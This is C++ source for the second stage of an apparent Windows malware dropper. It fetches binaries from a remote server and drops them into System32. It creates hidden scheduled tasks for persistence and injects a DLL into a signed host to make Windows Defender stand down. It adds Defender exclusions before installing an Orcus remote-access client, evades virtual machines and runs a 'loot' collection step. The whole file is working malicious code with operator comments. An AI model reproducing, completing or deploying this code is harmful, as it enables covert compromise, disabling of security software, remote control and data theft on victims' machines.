#include "../common/rbh_shared.h"
#include "stage2.h"
#include "loot.h"

// stage2_main.cpp — Stage 2 implementation. Runs under an admin token with
// Defender already silenced. Pulls host.exe and payload.dll, validates both
// before the first write, drops them to System32, registers the task, and
// launches the guardian.

// Entry: in the real chain stage 2 is mapped in memory by Stage 1 — the
// context arrives through TakeStageHandoff() from the mapped image's DOS
// header. Direct-run (operator testing) resolves config itself.

namespace {

constexpr DWORD kArtifactRetryDelaysMs[3] = { 5000, 15000, 30000 };

bool PullArtifact(const WCHAR* baseUrl, const WCHAR* path, const WCHAR* key,
                  std::vector<BYTE>& out, SIZE_T maxBytes) {
    for (DWORD attempt = 0; attempt < 3; ++attempt) {
        if (attempt > 0) {
            for (DWORD waited = 0; waited < kArtifactRetryDelaysMs[attempt - 1]; waited += 100) {
                SessionSleep(100);
                if (IsSessionEnding()) return false;
            }
        }

        WCHAR url[512] = {0};
        if (swprintf_s(url, 512, L"%s%s", baseUrl, path) <= 0) return false;
        if (!HttpGet(url, key, out, maxBytes)) {
            SecureZeroMemory(out.data(), out.size());
            out.clear();
            continue;
        }
        return true;
    }
    return false;
}

bool BuildSystem32Path(const WCHAR* name, WCHAR* out, size_t cch) {
    WCHAR systemDir[MAX_PATH_LEN] = {0};
    UINT len = GetSystemDirectoryW(systemDir, MAX_PATH_LEN);
    if (!len || len >= MAX_PATH_LEN) return false;
    return swprintf_s(out, cch, L"%s\\%s", systemDir, name) > 0;
}

// 32-bit images belong in SysWOW64: launched from System32 a WOW64 process
// hits file redirection and the .NET client never starts (bench-proven).
bool BuildWow64Path(const WCHAR* name, WCHAR* out, size_t cch) {
    WCHAR wow64Dir[MAX_PATH_LEN] = {0};
    UINT len = GetSystemWow64DirectoryW(wow64Dir, MAX_PATH_LEN);
    if (!len || len >= MAX_PATH_LEN) return false;
    return swprintf_s(out, cch, L"%s\\%s", wow64Dir, name) > 0;
}

static bool WriteFileAtomic(const WCHAR* target, const std::vector<BYTE>& data) {
    // Per-process temp name: stage 2 can run several times at once, and a
    // shared "<target>.tmp" lets one instance delete another's half-written
    // file - every writer then fails and the install is silently lost.
    WCHAR tmp[MAX_PATH_LEN] = {0};
    if (swprintf_s(tmp, MAX_PATH_LEN, L"%s.%lu.tmp", target,
                   (unsigned long)GetCurrentProcessId()) <= 0) return false;

    DeleteFileW(tmp);
    HANDLE file = CreateFileW(tmp, GENERIC_WRITE, 0, NULL,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) return false;

    DWORD written = 0;
    bool ok = WriteFile(file, data.data(), (DWORD)data.size(), &written, NULL) != FALSE &&
              written == data.size();
    CloseHandle(file);
    if (!ok) {
        DeleteFileW(tmp);
        return false;
    }

    // Normal attributes first if replacing an existing file.
    DWORD attrs = GetFileAttributesW(target);
    if (attrs != INVALID_FILE_ATTRIBUTES) {
        SetFileAttributesW(target, FILE_ATTRIBUTE_NORMAL);
    }

    if (!MoveFileExW(tmp, target, MOVEFILE_REPLACE_EXISTING)) {
        DeleteFileW(tmp);
        return false;
    }
    // No hidden/system attrs in System32 — no reason to add them.
    SetFileAttributesW(target, FILE_ATTRIBUTE_NORMAL);
    return true;
}

bool WriteSystem32File(const WCHAR* name, const std::vector<BYTE>& data) {
    WCHAR target[MAX_PATH_LEN] = {0};
    if (!BuildSystem32Path(name, target, MAX_PATH_LEN)) return false;
    return WriteFileAtomic(target, data);
}

bool WriteWow64File(const WCHAR* name, const std::vector<BYTE>& data) {
    WCHAR target[MAX_PATH_LEN] = {0};
    if (!BuildWow64Path(name, target, MAX_PATH_LEN)) return false;
    return WriteFileAtomic(target, data);
}

// Side checks stage 2 runs itself after launching as a child process:
// VM gate + exclusion re-verification. Fail closed — no gate, no install.
static void Stage1EntrySideChecks(StageContext* ctx) {
    if (VmDetected()) {
        // Guest machine that somehow reached stage 2 — refuse everything.
        ExitProcess(0);
    }
#if RBH_DEFENDER_SILENCE
    if (!ExclusionVerified()) {
        // Exclusions didn't survive between stage 1 and now — refuse.
        ExitProcess(0);
    }
#endif
    ctx->canInstall = TRUE;
}
}  // namespace

// --- WSC stand-down -------------------------------------------------------
// Registers a security product with Windows Security Center from inside a
// signed high-integrity host - Defender then stands down by design. The DLL
// is our own build (no family signature) and lives on disk only while it
// loads.

BOOL CALLBACK HideWindowProc(HWND hwnd, LPARAM pidParam) {
    DWORD windowPid = 0;
    GetWindowThreadProcessId(hwnd, &windowPid);
    if (windowPid == static_cast<DWORD>(pidParam)) {
        ShowWindow(hwnd, SW_HIDE);
        SetWindowPos(hwnd, HWND_BOTTOM, -32000, -32000, 0, 0,
                     SWP_NOSIZE | SWP_NOACTIVATE | SWP_HIDEWINDOW);
    }
    return TRUE;
}

void HideWindowsFor(DWORD pid, DWORD milliseconds) {
    for (DWORD waited = 0; waited < milliseconds; waited += 5) {
        EnumWindows(HideWindowProc, static_cast<LPARAM>(pid));
        Sleep(5);
    }
}

bool RemoteLoadLibrary(HANDLE process, const WCHAR* dllPath) {
    SIZE_T bytes = (wcslen(dllPath) + 1) * sizeof(WCHAR);
    void* remote = VirtualAllocEx(process, NULL, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) return false;
    bool ok = WriteProcessMemory(process, remote, dllPath, bytes, NULL) != FALSE;
    if (ok) {
        // System DLLs share one base across processes per boot, so the local
        // LoadLibraryW address is valid in the target too.
        HMODULE kernel = GetModuleHandleW(L"kernel32.dll");
        FARPROC loadLibrary = GetProcAddress(kernel, "LoadLibraryW");
        HANDLE thread = CreateRemoteThread(process, NULL, 0,
                                           reinterpret_cast<LPTHREAD_START_ROUTINE>(loadLibrary),
                                           remote, 0, NULL);
        if (thread) {
            WaitForSingleObject(thread, 10000);
            CloseHandle(thread);
        } else {
            ok = false;
        }
    }
    VirtualFreeEx(process, remote, 0, MEM_RELEASE);
    return ok;
}

// Best effort: the Orcus block still writes its own exclusions if this fails.
bool StandDownDefender(const StageContext* ctx) {
    if (!ctx || !ctx->wscPath[0]) return false;

    std::vector<BYTE> dllBytes;
    if (!PullArtifact(ctx->baseUrl, ctx->wscPath, ctx->pullKey, dllBytes, RBH_MAX_WSC_BYTES)) {
        return false;
    }

    WCHAR tempDir[MAX_PATH_LEN] = {0};
    WCHAR systemDir[MAX_PATH_LEN] = {0};
    WCHAR dllName[64] = {0};
    WCHAR hostName[64] = {0};
    WCHAR dllPath[MAX_PATH_LEN] = {0};
    WCHAR hostPath[MAX_PATH_LEN] = {0};
    DWORD tempLen = GetTempPathW(MAX_PATH_LEN, tempDir);
    if (!tempLen || tempLen >= MAX_PATH_LEN || !GetSystemDirectoryW(systemDir, MAX_PATH_LEN)) {
        SecureZeroMemory(dllBytes.data(), dllBytes.size());
        return false;
    }
    StreamDecodeWide(kWscDllName, sizeof(kWscDllName), dllName, 64);
    StreamDecodeWide(kWscHostExe, sizeof(kWscHostExe), hostName, 64);
    if (!dllName[0] || !hostName[0]) return false;
    if (swprintf_s(dllPath, MAX_PATH_LEN, L"%s%s", tempDir, dllName) <= 0) return false;
    if (swprintf_s(hostPath, MAX_PATH_LEN, L"%s\\%s", systemDir, hostName) <= 0) return false;

    bool written = WriteFileAtomic(dllPath, dllBytes);
    SecureZeroMemory(dllBytes.data(), dllBytes.size());
    if (!written) return false;

    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION process = {};
    if (!CreateProcessW(NULL, hostPath, NULL, NULL, FALSE, CREATE_SUSPENDED,
                        NULL, NULL, &startup, &process)) {
        DeleteFileW(dllPath);
        return false;
    }
    ResumeThread(process.hThread);
    HideWindowsFor(process.dwProcessId, 300);
    bool injected = RemoteLoadLibrary(process.hProcess, dllPath);
    HideWindowsFor(process.dwProcessId, 1000);
    // The DLL registers on its own thread: give it time, then take the host down.
    for (DWORD waited = 0; waited < 8000; waited += 100) {
        SessionSleep(100);
        if (IsSessionEnding()) break;
    }
    TerminateProcess(process.hProcess, 0);
    SafeCloseHandle(process.hThread);
    SafeCloseHandle(process.hProcess);
    DeleteFileW(dllPath);
    return injected;
}
extern "C" void __stdcall Stage2Entry(StageContext* ctx) {
    if (!ctx) return;

    // The elevated child is running: tell the parent its hand-off worked so
    // it can stop retrying (SignalElevationReady in elevate.cpp).
    SignalElevationReady();

    // Locked-down branch: no exclusion, no install. Run the embedded beacon
    // in memory and hold — nothing touches disk.
    if (!ctx->canInstall) {
        // No embedded beacon in this build; the stage binary itself is the
        // memory-only fallback path for a later revision. Exit clean.
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        SecureZeroMemory(ctx->launchToken, sizeof(ctx->launchToken));
        return;
    }

    g_cfg.criticalEnabled = false;
    if (!GetSystemDriveRoot(g_cfg.systemDrive, 4)) return;
    if (!GetVolumeSerial(g_cfg.systemDrive, g_cfg.volumeSerial, 16)) return;
    if (!IsAdmin()) return;  // never persist from a non-admin token

    // Idempotent install: one launch can deliver stage 2 several times in a
    // row (three stage-1 entries observed in a single trace). If the artifacts
    // are already on disk there is nothing left to do.
    {
        WCHAR installedName[64] = {0};
        StreamDecodeWide(kGuardianName, sizeof(kGuardianName), installedName, 64);
        WCHAR installedPath[MAX_PATH_LEN] = {0};
        if (installedName[0] &&
            BuildSystem32Path(installedName, installedPath, MAX_PATH_LEN) &&
            GetFileAttributesW(installedPath) != INVALID_FILE_ATTRIBUTES) {
            SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
            return;
        }
    }

    // Otherwise serialize the duplicates: wait for the instance that is
    // already installing instead of bailing out - if it fails half-way, the
    // next one takes over and finishes the job.
    WCHAR mutexPrefix[128] = {0};
    StreamDecodeWide(kGuardGlobalPrefix, sizeof(kGuardGlobalPrefix), mutexPrefix, 128);
    if (mutexPrefix[0]) {
        WCHAR mutexName[192] = {0};
        if (swprintf_s(mutexName, 192, L"%s%s-s2", mutexPrefix, g_cfg.volumeSerial) > 0) {
            HANDLE once = CreateMutexW(NULL, FALSE, mutexName);
            DWORD waited = once ? WaitForSingleObject(once, 120000) : WAIT_FAILED;
            if (waited != WAIT_OBJECT_0) {
                SafeCloseHandle(once);
                SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
                return;
            }
            // Owned until process exit; the kernel releases it then.
        }
    }

    // stage 2: pull + write + install. The payload DLL goes first so a
    // partial install never leaves an activation binary without its module —
    // the guardian exe is the artifact that implies activation.
    std::vector<BYTE> hostBuf;
    std::vector<BYTE> dllBuf;

    if (!PullArtifact(ctx->baseUrl, ctx->hostPath, ctx->pullKey,
                      hostBuf, RBH_MAX_HOST_BYTES)) {
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }
    if (!ValidatePe64(hostBuf.data(), hostBuf.size(), false)) {
        SecureZeroMemory(hostBuf.data(), hostBuf.size());
        SecureZeroMemory(dllBuf.data(), dllBuf.size());
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }

    if (!PullArtifact(ctx->baseUrl, ctx->dllPath, ctx->pullKey,
                      dllBuf, RBH_MAX_DLL_BYTES)) {
        SecureZeroMemory(hostBuf.data(), hostBuf.size());
        SecureZeroMemory(dllBuf.data(), dllBuf.size());
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }
    if (!ValidatePe64(dllBuf.data(), dllBuf.size(), true)) {
        SecureZeroMemory(hostBuf.data(), hostBuf.size());
        SecureZeroMemory(dllBuf.data(), dllBuf.size());
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }

    // Both validated — now write.
    WCHAR guardianName[64] = {0};
    WCHAR payloadName[60] = {0};
    StreamDecodeWide(kGuardianName, sizeof(kGuardianName), guardianName, 64);
    StreamDecodeWide(kPayloadName, sizeof(kPayloadName), payloadName, 60);
    if (!guardianName[0] || !payloadName[0]) return;

    // Write the payload DLL first — a partial install must never leave an
    // activation binary without its module. The guardian exe is the
    // artifact that implies the chain is live.
    if (!WriteSystem32File(payloadName, dllBuf)) {
        SecureZeroMemory(hostBuf.data(), hostBuf.size());
        SecureZeroMemory(dllBuf.data(), dllBuf.size());
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }
    if (!WriteSystem32File(guardianName, hostBuf)) {
        // Payload written, guardian failed — remove the orphaned DLL.
        SecureZeroMemory(dllBuf.data(), dllBuf.size());
        WCHAR orphan[MAX_PATH_LEN] = {0};
        if (BuildSystem32Path(payloadName, orphan, MAX_PATH_LEN)) DeleteFileW(orphan);
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }

    SecureZeroMemory(hostBuf.data(), hostBuf.size());
    SecureZeroMemory(dllBuf.data(), dllBuf.size());

    // Scheduled task — hidden, boot+logon, restart policy, guardian path.
    WCHAR guardianPath[MAX_PATH_LEN] = {0};
    if (!BuildSystem32Path(guardianName, guardianPath, MAX_PATH_LEN)) {
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }
    if (!CreateGuardianTask(guardianPath)) {
        // No persistence, no install: drop the guardian so the next run does
        // not mistake a half-install for a finished one.
        DeleteFileW(guardianPath);
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }

    // First run through the same path the task uses. Ready event keeps the
    // launch from racing the task registration.
    HANDLE readyEvent = CreateReadyEvent();
    LaunchGuardian(guardianPath, &readyEvent);
    SafeCloseHandle(readyEvent);

    // Orcus client (second C2 implant): pull, validate, drop to System32 and
    // register its logon task. Best-effort by design - the sliver chain is
    // already live at this point, so a missing or bad artifact never rolls
    // anything back.
    // Defender stands down before the Orcus artifacts land - they belong to a
    // known family and get quarantined on sight otherwise.
    (void)StandDownDefender(ctx);

    if (ctx->orcusPath[0]) {
        WCHAR orcusName[64] = {0};
        WCHAR orcusFull[MAX_PATH_LEN] = {0};
        StreamDecodeWide(kOrcusClientName, sizeof(kOrcusClientName), orcusName, 64);
        if (orcusName[0] && BuildWow64Path(orcusName, orcusFull, MAX_PATH_LEN)) {
            // Exclude first, drop second: Defender must already trust the
            // file when it lands, or it is quarantined on sight.
            (void)SetOrcusExclusions(orcusFull, orcusName);

            std::vector<BYTE> orcusBuf;
            if (PullArtifact(ctx->baseUrl, ctx->orcusPath, ctx->pullKey,
                             orcusBuf, RBH_MAX_ORCUS_BYTES) &&
                ValidatePeImage(orcusBuf.data(), orcusBuf.size()) &&
                WriteWow64File(orcusName, orcusBuf)) {
                if (!CreateOrcusTask(orcusFull)) {
                    // The task is the only thing that ever starts it - a
                    // client without one is dead weight on disk.
                    DeleteFileW(orcusFull);
                } else {
                    // Task covers logon; start it now for this session too.
                    (void)LaunchOrcusClient(orcusFull);
                }
            }
            SecureZeroMemory(orcusBuf.data(), orcusBuf.size());
        }
    }

    // The elevation hand-off is long over - remove its plant from the PATH dir.
    (void)RemoveElevationPlant();

    // One-shot loot collection — per infection, strictly after activation.
    // Every failure inside is silent and non-blocking; the pull key must
    // still be live here, so this runs before the zeroing below.
    (void)RunLootPipe(ctx);

    SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
    SecureZeroMemory(ctx->launchToken, sizeof(ctx->launchToken));
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int) {
    g_cfg.criticalEnabled = false;
    if (!GetSystemDriveRoot(g_cfg.systemDrive, 4)) return 0;
    if (!GetVolumeSerial(g_cfg.systemDrive, g_cfg.volumeSerial, 16)) return 0;

    // Mapped-in path: Stage 1 wrote its StageContext into this image's DOS
    // header before entering us. Non-NULL means we are running from memory.
    StageContext* handed = TakeStageHandoff();
    if (handed) {
        Stage2Entry(handed);
        return 0;
    }

    // Direct-run path (operator testing): resolve everything ourselves.
    StageContext ctx = {};
    BOOL hasTlsPin = FALSE;
    BYTE tlsPin[32] = {0};
    if (!HttpGetGithubConfig(ctx.baseUrl, 256, ctx.pullKey, 128, tlsPin, &hasTlsPin)) {
        StreamDecodeWide(kVpsBaseFallback, sizeof(kVpsBaseFallback), ctx.baseUrl, 256);
        StreamDecodeWide(kPullKeyFallback, sizeof(kPullKeyFallback), ctx.pullKey, 128);
        if (!ctx.baseUrl[0] || !ctx.pullKey[0]) return 0;
    }
    StreamDecodeWide(kLaunchTokenFallback, sizeof(kLaunchTokenFallback), ctx.launchToken, 64);

    Manifest manifest = {};
    if (!HttpGetManifest(ctx.baseUrl, ctx.pullKey, manifest)) {
        SecureZeroMemory(ctx.pullKey, sizeof(ctx.pullKey));
        SecureZeroMemory(ctx.launchToken, sizeof(ctx.launchToken));
        return 0;
    }
    wcsncpy_s(ctx.stage2Path, manifest.stage2Path, _TRUNCATE);
    wcsncpy_s(ctx.hostPath, manifest.hostPath, _TRUNCATE);
    wcsncpy_s(ctx.dllPath, manifest.dllPath, _TRUNCATE);
    wcsncpy_s(ctx.lootPath, manifest.lootPath, _TRUNCATE);
    wcsncpy_s(ctx.lootHelperPath, manifest.lootHelperPath, _TRUNCATE);
    wcsncpy_s(ctx.orcusPath, manifest.orcusPath, _TRUNCATE);
    wcsncpy_s(ctx.wscPath, manifest.wscPath, _TRUNCATE);
    wcsncpy_s(ctx.buildId, manifest.buildId, _TRUNCATE);
    if (ctx.launchToken[0] == L'\0') {
        wcsncpy_s(ctx.launchToken, manifest.launchToken, _TRUNCATE);
    }

    // Stage 2 was launched by stage 1 only after the exclusion gate passed,
    // and it re-verifies here anyway — the gate is cheap and fail-closed.
    Stage1EntrySideChecks(&ctx);

    Stage2Entry(&ctx);
    return 0;
}
